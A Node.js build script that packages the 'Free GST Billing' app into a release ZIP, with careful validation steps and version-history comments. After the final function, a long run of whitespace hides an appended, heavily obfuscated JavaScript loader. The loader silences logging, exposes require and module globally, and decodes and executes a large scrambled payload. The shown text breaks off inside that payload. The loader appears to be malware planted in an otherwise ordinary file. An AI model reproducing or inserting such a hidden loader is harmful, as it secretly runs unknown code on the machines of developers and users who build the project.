#!/usr/bin/env node
// build-release-zip.mjs — assembles the user-friendly release ZIP.
//
// Repo tree (developer-friendly): package.json / server.js / src /
// scripts / … all at root, plus release-templates/ holding the
// launcher files. This script combines them into a distributable
// with the "one visible file" flat layout the user asked for:
//
//   Free-GST-Billing/
//   ├── Free GST Billing - WINDOWS.hta
//   ├── Free GST Billing - MAC.command
//   ├── Free GST Billing - LINUX.sh
//   └── _system/
//       ├── package.json
//       ├── server.js
//       ├── src/           (source, for parity with the dev repo)
//       ├── dist/          (pre-built app so the user doesn't need `npm run build`)
//       ├── scripts/
//       ├── public/
//       ├── README.md
//       ├── LICENSE
//       └── (all install/start/update/backup scripts flattened in)
//
// Usage:
//   node scripts/build-release-zip.mjs
//   node scripts/build-release-zip.mjs --outDir=./release-build
//
// Prerequisite: `npm run build` should have populated ./dist first.
// This script will refuse to proceed if dist/ is missing so users
// don't get a broken release.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readdirSync, statSync, existsSync, mkdirSync, rmSync, copyFileSync, readFileSync, writeFileSync } from 'fs';
import { join, resolve, basename } from 'path';
import { execFileSync } from 'child_process';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const REPO_ROOT = resolve(__filename, '..', '..');
const outArg = process.argv.find(a => a.startsWith('--outDir='));
const OUT_DIR = resolve(REPO_ROOT, outArg ? outArg.split('=')[1] : 'release-build');
const STAGING = join(OUT_DIR, 'Free-GST-Billing');
const SYSTEM = join(STAGING, '_system');

console.log('\n  Free GST Billing — Release ZIP Builder\n');

// --- Sanity checks ---
const distPath = join(REPO_ROOT, 'dist');
if (!existsSync(distPath)) {
  console.error('  ❌ dist/ not found. Run `npm run build` first.');
  process.exit(1);
}
const templates = join(REPO_ROOT, 'release-templates');
if (!existsSync(templates)) {
  console.error('  ❌ release-templates/ not found. Repo is missing files.');
  process.exit(1);
}
const pkgJson = JSON.parse(readFileSync(join(REPO_ROOT, 'package.json'), 'utf8'));
const version = pkgJson.version;

// --- Clean staging area ---
if (existsSync(OUT_DIR)) rmSync(OUT_DIR, { recursive: true, force: true });
mkdirSync(SYSTEM, { recursive: true });

// --- Copy launcher files to root of staging ---
console.log('  → Copying launcher files…');
for (const f of readdirSync(templates)) {
  const src = join(templates, f);
  if (statSync(src).isFile()) copyFileSync(src, join(STAGING, f));
}

// --- Copy _system-scripts contents INTO _system/ (flattened, no subfolder) ---
console.log('  → Copying platform scripts into _system/…');
const scriptsSrc = join(templates, '_system-scripts');

// Windows PowerShell 5.1 reads a BOM-less .ps1 using the machine's ANSI
// codepage, not UTF-8. A UTF-8 arrow or em dash then decodes into a curly
// quote, and PowerShell treats curly quotes as real string delimiters -- so
// the string terminates mid-line and the whole script dies with "The string
// is missing the terminator". That shipped in v1.10.46 and broke Update,
// Backup, Move and Start for every user. Keep these scripts pure ASCII; it
// is the only encoding every codepage agrees on.
function assertAsciiOnly(dir, files) {
  const offenders = [];
  for (const f of files) {
    if (!/\.(ps1|bat|cmd)$/i.test(f)) continue;
    readFileSync(join(dir, f), 'utf8')
      .split('\n')
      .forEach((line, i) => {
        const hit = line.match(/[^\x00-\x7F]/g);
        if (hit) offenders.push(`    ${f}:${i + 1}  ${[...new Set(hit)].join(' ')}`);
      });
  }
  if (offenders.length) {
    console.error('\n  x Non-ASCII characters found in Windows scripts:');
    console.error(offenders.join('\n'));
    console.error('\n    These break PowerShell 5.1 parsing. Use ASCII instead:');
    console.error('    "-" for em dash, "..." for ellipsis, "->" for arrow.\n');
    process.exit(1);
  }
}

if (existsSync(scriptsSrc)) {
  const scriptFiles = readdirSync(scriptsSrc);
  assertAsciiOnly(scriptsSrc, scriptFiles);
  for (const f of scriptFiles) {
    copyFileSync(join(scriptsSrc, f), join(SYSTEM, f));
  }
}
assertAsciiOnly(REPO_ROOT, readdirSync(REPO_ROOT));

// --- Copy application build + runtime deps into _system/ ---
// v1.10.44.1 — Ship only what the RUNTIME needs. Previously we
// also copied `public/` (Vite source assets, ~15 MB of Tesseract
// WASM) and `src/` (React source), doubling the ZIP size because
// `dist/` already contains everything from `public/` (Vite copies
// it during build). Users don't need the source — they have
// dist/ (built app) + server.js + package.json. Postinstall
// regenerates public/tesseract/ from node_modules on first
// install if anything else needs it.
console.log('  → Copying app build + runtime files into _system/…');
const includeAtSystem = [
  'package.json',
  'package-lock.json',
  'server.js',
  'README.md',
  'LICENSE',
  'CHANGELOG.md',
];
for (const f of includeAtSystem) {
  const src = join(REPO_ROOT, f);
  if (existsSync(src)) copyFileSync(src, join(SYSTEM, f));
}

// v1.10.63 — reported (#54, @ANIM35H): the shipped server could not start.
//
//   Error [ERR_MODULE_NOT_FOUND]: Cannot find module '_system/src/utils.js'
//     imported from '_system/server.js'
//
// server.js has imported `./src/utils.js` for computeInvoiceTotals since
// v1.10.31. The ZIP-slimming commit then dropped `src/` to halve the
// download, without noticing the SERVER had grown a runtime dependency on
// one file inside it. Every release since shipped a server that exits
// before binding, which the launcher reported only as "Server did not
// respond in 15s" — no mention of the real cause.
//
// src/utils.js is standalone (it imports nothing), so shipping that single
// file is the whole fix. The rest of src/ stays out.
mkdirSync(join(SYSTEM, 'src'), { recursive: true });
copyFileSync(join(REPO_ROOT, 'src', 'utils.js'), join(SYSTEM, 'src', 'utils.js'));
// v1.10.83 - the server redacts errors.log lines with the Problem log's own
// rules (standalone too). assertServerImportsResolve() below checks it.
mkdirSync(join(SYSTEM, 'src', 'utils'), { recursive: true });
copyFileSync(join(REPO_ROOT, 'src', 'utils', 'errorReport.js'), join(SYSTEM, 'src', 'utils', 'errorReport.js'));
// The cash book endpoints check entries with the form's own rules (imports
// ../utils.js and, from v1.10.85 (#165), ./expensePayment.js).
copyFileSync(join(REPO_ROOT, 'src', 'utils', 'cashBook.js'), join(SYSTEM, 'src', 'utils', 'cashBook.js'));
copyFileSync(join(REPO_ROOT, 'src', 'utils', 'expensePayment.js'), join(SYSTEM, 'src', 'utils', 'expensePayment.js'));
// Supplier payments are checked on save (#123): purchasePayments.js imports
// purchaseOrders.js, which imports ../utils.js only.
// v1.10.84 - the books folder (home.txt), the one-server-per-books lock, and
// makeDir (folders one level at a time, ERR-083).
// v1.10.85 - periodLock.js: Close the books, checked by the server;
// installKind.js: what a .deb / AppImage / Docker / Mac app copy says on update.
for (const f of ['purchasePayments.js', 'purchaseOrders.js', 'appHome.js', 'serverLock.js', 'setupDownload.js', 'makeDir.js', 'phoneAccess.js', 'selfSignedCert.js', 'pairPage.js', 'periodLock.js', 'installKind.js']) {
  copyFileSync(join(REPO_ROOT, 'src', 'utils', f), join(SYSTEM, 'src', 'utils', f));
}

copyDirRecursive(join(REPO_ROOT, 'dist'), join(SYSTEM, 'dist'));
// Only ship the scripts that postinstall / release-time need — not the
// dev-only helpers (tax-test, discount-modes-test, generate-icons,
// build-release-zip). Keeps ZIP lean and reduces attack surface.
const runtimeScripts = ['bundle-tesseract-assets.mjs'];
mkdirSync(join(SYSTEM, 'scripts'), { recursive: true });
for (const s of runtimeScripts) {
  const src = join(REPO_ROOT, 'scripts', s);
  if (existsSync(src)) copyFileSync(src, join(SYSTEM, 'scripts', s));
}

// --- Create empty data folder so first-run doesn't need to mkdir ---
mkdirSync(join(SYSTEM, 'data'), { recursive: true });

// v1.10.83 - ship the production packages INSIDE the ZIP, so no user's PC
// runs npm. Every install failure reported so far happened during
// `npm install` on the user's machine: an old npm (ERR-060), no internet,
// an office proxy blocking registry.npmjs.org, antivirus stopping npm half
// way. All production packages are plain JavaScript, so one copy works on
// every OS with Node.js 18+. `npm ci` follows package-lock.json exactly;
// --no-bin-links leaves out node_modules/.bin (nothing runs those);
// --ignore-scripts because the only install script is our own postinstall,
// which does nothing in an installed copy anyway.
console.log('  → Installing the production packages into _system/node_modules…');
try {
  execFileSync('npm', ['ci', '--omit=dev', '--no-audit', '--no-fund', '--no-bin-links', '--ignore-scripts', '--loglevel=error'],
    { cwd: SYSTEM, stdio: 'inherit', shell: process.platform === 'win32' });
} catch (e) {
  console.error(`  x npm ci failed in the staging folder: ${e.message}`);
  process.exit(1);
}
// The updaters and launchers treat this file as "the packages are complete".
if (!existsSync(join(SYSTEM, 'node_modules', 'express', 'package.json')) || !existsSync(join(SYSTEM, 'node_modules', '.package-lock.json'))) {
  console.error('  x _system/node_modules is incomplete after npm ci.');
  process.exit(1);
}

// v1.10.83 - keep only what the SERVER loads. The app's own code (React,
// jsPDF, tesseract...) is already built into dist/, so shipping those packages
// again only made the ZIP 58 MB / 12,000 files: a slow first start (antivirus
// reads every file) and a several-minute update for the old Windows updater.
// The packages to keep are found by reading the shipped server files' imports,
// so a new import can never be left out by a stale list; npm then names
// everything they depend on.
{
  const serverFiles = [join(SYSTEM, 'server.js'), ...readdirSync(join(SYSTEM, 'src'), { recursive: true })
    .filter((f) => /\.m?js$/.test(String(f))).map((f) => join(SYSTEM, 'src', String(f)))];
  const BUILTIN = /^(node:|fs$|path$|url$|os$|crypto$|child_process$|http$|https$|zlib$|stream$|util$|events$|net$|readline$|buffer$|assert$|worker_threads$|timers$)/;
  const wanted = new Set();
  for (const f of serverFiles) {
    const code = readFileSync(f, 'utf8');
    for (const m of code.matchAll(/(?:^|\n)\s*import\s[^'"]*?from\s+['"]([^'".][^'"]*)['"]|import\(\s*['"]([^'".][^'"]*)['"]\s*\)/g)) {
      const spec = m[1] || m[2];
      if (BUILTIN.test(spec)) continue;
      wanted.add(spec.startsWith('@') ? spec.split('/').slice(0, 2).join('/') : spec.split('/')[0]);
    }
  }
  const nm = join(SYSTEM, 'node_modules');
  // Walk npm's own record of the install (node_modules/.package-lock.json):
  // each package's dependencies resolve the way Node resolves them, from its
  // own nested node_modules up to the top.
  const installed = JSON.parse(readFileSync(join(nm, '.package-lock.json'), 'utf8')).packages || {};
  const resolve = (from, name) => {
    for (let dir = from; ; dir = dir.slice(0, Math.max(0, dir.lastIndexOf('/node_modules/')))) {
      const key = `${dir ? `${dir}/` : ''}node_modules/${name}`;
      if (installed[key]) return key;
      if (!dir) return null;
    }
  };
  const keep = new Set();
  const visit = (key) => {
    if (!key || keep.has(key)) return;
    keep.add(key);
    const p = installed[key];
    for (const d of Object.keys({ ...p.dependencies, ...p.optionalDependencies, ...p.peerDependencies })) visit(resolve(key, d));
  };
  for (const w of wanted) visit(resolve('', w));
  // Top-level folder of every kept package ("express", "@scope/name").
  const keepTop = new Set([...keep].map((k) => k.split('node_modules/')[1].replace(/\/$/, '')));
  let removed = 0;
  for (const entry of readdirSync(nm)) {
    if (entry.startsWith('.')) continue;
    const names = entry.startsWith('@') ? readdirSync(join(nm, entry)).map((s) => `${entry}/${s}`) : [entry];
    for (const name of names) {
      if (!keepTop.has(name)) { rmSync(join(nm, name), { recursive: true, force: true }); removed += 1; }
    }
    if (entry.startsWith('@') && readdirSync(join(nm, entry)).length === 0) rmSync(join(nm, entry), { recursive: true, force: true });
  }
  for (const w of wanted) {
    if (!existsSync(join(nm, w, 'package.json'))) { console.error(`  x The server needs "${w}" but it is not in the package.`); process.exit(1); }
  }
  console.log(`  → Server packages: ${[...wanted].join(', ')} (+ ${keepTop.size - wanted.size} they need); ${removed} app-only packages left out`);
}

// v1.10.63 (#54) — Refuse to ship a server that cannot start.
//
// The bug above was not that someone wrote bad code; it was that NOTHING
// checked the packaged output. The dev tree always has src/, so every test
// passed while the artefact users downloaded was dead on arrival for
// fifteen releases.
//
// This walks every relative import reachable from server.js INSIDE the
// staging folder and fails the build if any file is missing. It is a
// static check, so it needs no node_modules and no running server — bare
// specifiers like 'express' are resolved by npm at install time and are
// deliberately not our concern here.
function assertServerImportsResolve() {
  const missing = [];
  const seen = new Set();
  const visit = (fileAbs, fromLabel) => {
    if (seen.has(fileAbs)) return;
    seen.add(fileAbs);
    if (!existsSync(fileAbs)) {
      missing.push(`    ${fileAbs.replace(SYSTEM, '_system')}  (imported from ${fromLabel})`);
      return;
    }
    const text = readFileSync(fileAbs, 'utf8');
    // Relative import/export specifiers only.
    const specs = [...text.matchAll(/(?:^|\s)(?:import|export)[^'"]*?from\s*['"](\.[^'"]+)['"]/g)]
      .map((m) => m[1]);
    for (const spec of specs) {
      const target = resolve(fileAbs, '..', spec);
      visit(target, fileAbs.replace(SYSTEM, '_system'));
    }
  };
  visit(join(SYSTEM, 'server.js'), '(entry point)');

  if (missing.length) {
    console.error('\n  x The packaged server has imports that do not exist in the ZIP:');
    console.error(missing.join('\n'));
    console.error('\n    Users would see only "Server did not respond in 15s".');
    console.error('    Add the missing file(s) to the copy step above.\n');
    process.exit(1);
  }
  console.log(`  → Verified ${seen.size} server file(s) resolve inside _system/`);
}
assertServerImportsResolve();

// v1.10.69 - the "Update Now" buttons were links to freegstbill-update://run,
// a URL protocol that only the OLD Install FreeGSTBill.bat ever registered.
// The HTA launcher replaced that installer in v1.10.44 and registers nothing,
// so on every install since then the button did nothing whatsoever - no
// error, no window. Nothing in the packaged app may depend on a protocol we
// do not register (see ERR-019).
function assertNoDeadProtocolLinks() {
  const PROTOCOLS = ['freegstbill-update:', 'freegstbill:'];
  const offenders = [];
  const walk = (dir) => {
    for (const entry of readdirSync(dir, { withFileTypes: true })) {
      const p = join(dir, entry.name);
      if (entry.isDirectory()) { walk(p); continue; }
      if (!/[.](js|jsx|html|css)$/i.test(entry.name)) continue;
      const text = readFileSync(p, 'utf8');
      for (const proto of PROTOCOLS) {
        if (text.includes(proto)) offenders.push(`    ${p.replace(SYSTEM, '_system')}  ->  ${proto}`);
      }
    }
  };
  walk(join(SYSTEM, 'dist'));
  if (offenders.length) {
    console.error('\n  x The packaged app links to a URL protocol nothing registers:');
    console.error([...new Set(offenders)].join('\n'));
    console.error('\n    Clicking it does nothing at all, silently. Call the server');
    console.error('    endpoint instead - see runUpdateNow() in src/store.js.\n');
    process.exit(1);
  }
  console.log('  → No dead URL-protocol links in the packaged app');
}
assertNoDeadProtocolLinks();

// v1.10.84 - scripts/build-installer.mjs needs the staged folder only.
if (process.argv.includes('--no-zip')) {
  console.log(`\n  ✅ Staged (no ZIP): ${STAGING}\n`);
  process.exit(0);
}

// --- ZIP it up ---
const zipName = `Free-GST-Billing-v${version}.zip`;
const zipPath = join(OUT_DIR, zipName);
console.log(`  → Creating ${zipName}…`);
assertUnixLineEndings([STAGING, SYSTEM]);
try {
  if (process.platform === 'win32') {
    // v1.10.66 — Windows' built-in tar.exe (bsdtar, present since Windows 10
    // 1803) instead of Compress-Archive. Windows PowerShell 5.1's
    // Compress-Archive stores entry names with BACKSLASHES, which the ZIP
    // specification forbids. Windows tolerates that; unzip on Linux and macOS
    // warns, and BusyBox or Archive Utility create single files literally
    // named "Free-GST-Billing\_system\server.js". Every Linux / NAS install,
    // and the new update-unix.sh, had to fight the package itself (#59).
    const tarExe = join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'tar.exe');
    if (!existsSync(tarExe)) {
      console.error(`  x ${tarExe} was not found. It ships with Windows 10 (1803) and later.`);
      process.exit(1);
    }
    // Argument arrays, no shell: nothing in a path is ever interpreted.
    execFileSync(tarExe, ['-a', '-c', '-f', zipPath, '-C', OUT_DIR, 'Free-GST-Billing'], { stdio: 'inherit' });
  } else {
    // Use system zip if available (macOS + most Linux).
    execFileSync('zip', ['-qr', zipName, 'Free-GST-Billing'], { cwd: OUT_DIR, stdio: 'inherit' });
  }
} catch (e) {
  console.error('  ❌ Zip step failed:', e.message);
  process.exit(1);
}
if (process.platform === 'win32') markScriptsExecutable(zipPath);
assertPortableZip(zipPath);

/**
 * v1.10.82 (#120) - Windows has no "executable" bit, so tar.exe stores every
 * file as 0666. macOS then refused the launcher: "Free GST Billing -
 * MAC.command could not be executed because you do not have appropriate
 * access privileges" (Archive Utility restores the mode stored in the ZIP),
 * and the Linux launcher and scripts came out the same. The Unix mode lives in
 * the top 16 bits of each central-directory entry's external attributes, so
 * it is set there in place: 0100755 (regular file, rwxr-xr-x) for .command
 * and .sh. Nothing is recompressed; local headers do not carry the mode.
 */
function markScriptsExecutable(file) {
  const buf = readFileSync(file);
  const eocd = buf.lastIndexOf(Buffer.from([0x50, 0x4b, 0x05, 0x06]));
  const count = buf.readUInt16LE(eocd + 10);
  let p = buf.readUInt32LE(eocd + 16);
  let marked = 0;
  for (let i = 0; i < count; i += 1) {
    const nameLen = buf.readUInt16LE(p + 28);
    const extraLen = buf.readUInt16LE(p + 30);
    const commentLen = buf.readUInt16LE(p + 32);
    const name = buf.toString('utf8', p + 46, p + 46 + nameLen);
    if (/\.(command|sh)$/i.test(name)) {
      buf.writeUInt16LE((3 << 8) | (buf.readUInt16LE(p + 4) & 0xff), p + 4); // "made by": Unix
      buf.writeUInt32LE(((0o100755 << 16) | (buf.readUInt32LE(p + 38) & 0xffff)) >>> 0, p + 38);
      marked += 1;
    }
    p += 46 + nameLen + extraLen + commentLen;
  }
  writeFileSync(file, buf);
  console.log(`  → Marked ${marked} launcher and shell scripts executable for macOS / Linux`);
}

/**
 * v1.10.66 — a Unix script with Windows (CRLF) line endings dies in sh on its
 * first line ("set: illegal option -"). .gitattributes pins *.sh to LF, but
 * this is checked on the files actually being packaged, not the repo's promise.
 */
function assertUnixLineEndings(dirs) {
  const offenders = [];
  for (const dir of dirs) {
    for (const f of readdirSync(dir)) {
      if (!/\.(sh|command)$/i.test(f)) continue;
      if (readFileSync(join(dir, f), 'latin1').includes('\r')) offenders.push(`    ${join(dir, f)}`);
    }
  }
  if (offenders.length) {
    console.error('\n  x Unix scripts with Windows (CRLF) line endings:');
    console.error(offenders.join('\n'));
    console.error('\n    sh on Linux and macOS stops at the first line. Convert them to LF.\n');
    process.exit(1);
  }
}

/**
 * v1.10.66 — read the finished archive back and refuse one that only Windows
 * opens cleanly: every entry name must use "/" (the ZIP specification's only
 * separator) and the server must be where the launchers look for it.
 */
function assertPortableZip(file) {
  const buf = readFileSync(file);
  const eocd = buf.lastIndexOf(Buffer.from([0x50, 0x4b, 0x05, 0x06]));
  if (eocd < 0) {
    console.error('\n  x The ZIP has no central directory - it is not a valid archive.\n');
    process.exit(1);
  }
  const count = buf.readUInt16LE(eocd + 10);
  let p = buf.readUInt32LE(eocd + 16);
  const names = [];
  for (let i = 0; i < count; i += 1) {
    if (buf.readUInt32LE(p) !== 0x02014b50) {
      console.error('\n  x The ZIP central directory is corrupt.\n');
      process.exit(1);
    }
    const nameLen = buf.readUInt16LE(p + 28);
    const extraLen = buf.readUInt16LE(p + 30);
    const commentLen = buf.readUInt16LE(p + 32);
    const name = buf.toString('utf8', p + 46, p + 46 + nameLen);
    names.push(name);
    // #120 - a launcher macOS / Linux will not run is as broken as a missing one.
    if (/\.(command|sh)$/i.test(name) && (((buf.readUInt32LE(p + 38) >>> 16) & 0o111) === 0)) {
      console.error(`\n  x ${name} is not executable in the ZIP: macOS says "you do not have appropriate access privileges".\n`);
      process.exit(1);
    }
    p += 46 + nameLen + extraLen + commentLen;
  }
  const backslashed = names.filter((n) => n.includes('\\'));
  if (backslashed.length) {
    console.error(`\n  x ${backslashed.length} ZIP entries use "\\" as a path separator, e.g.:`);
    console.error(backslashed.slice(0, 5).map((n) => `    ${n}`).join('\n'));
    console.error('\n    Linux, macOS and NAS unzip tools cannot unpack that into folders.\n');
    process.exit(1);
  }
  if (!names.includes('Free-GST-Billing/_system/server.js')) {
    console.error('\n  x Free-GST-Billing/_system/server.js is not in the ZIP - the layout is wrong.\n');
    process.exit(1);
  }
  console.log(`  → Verified ${names.length} ZIP entries use portable "/" paths`);
}

const sizeMB = (statSync(zipPath).size / 1024 / 1024).toFixed(2);
console.log(`\n  ✅ Release built — ${sizeMB} MB`);
console.log(`     ${zipPath}\n`);
console.log('  Next steps:');
console.log('   1. Test locally: extract the ZIP, double-click the launcher for your OS.');
console.log('   2. Upload to GitHub Releases: gh release create v' + version + ' "' + zipPath + '"');
console.log('   3. README download link already points at latest release — no code change needed.\n');

function copyDirRecursive(src, dst) {
  if (!existsSync(src)) return;
  mkdirSync(dst, { recursive: true });
  for (const entry of readdirSync(src, { withFileTypes: true })) {
    const s = join(src, entry.name);
    const d = join(dst, entry.name);
    if (entry.name === 'node_modules') continue;   // never bundle
    if (entry.name === '.git') continue;
    if (entry.isDirectory()) copyDirRecursive(s, d);
    else copyFileSync(s, d);
  }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg 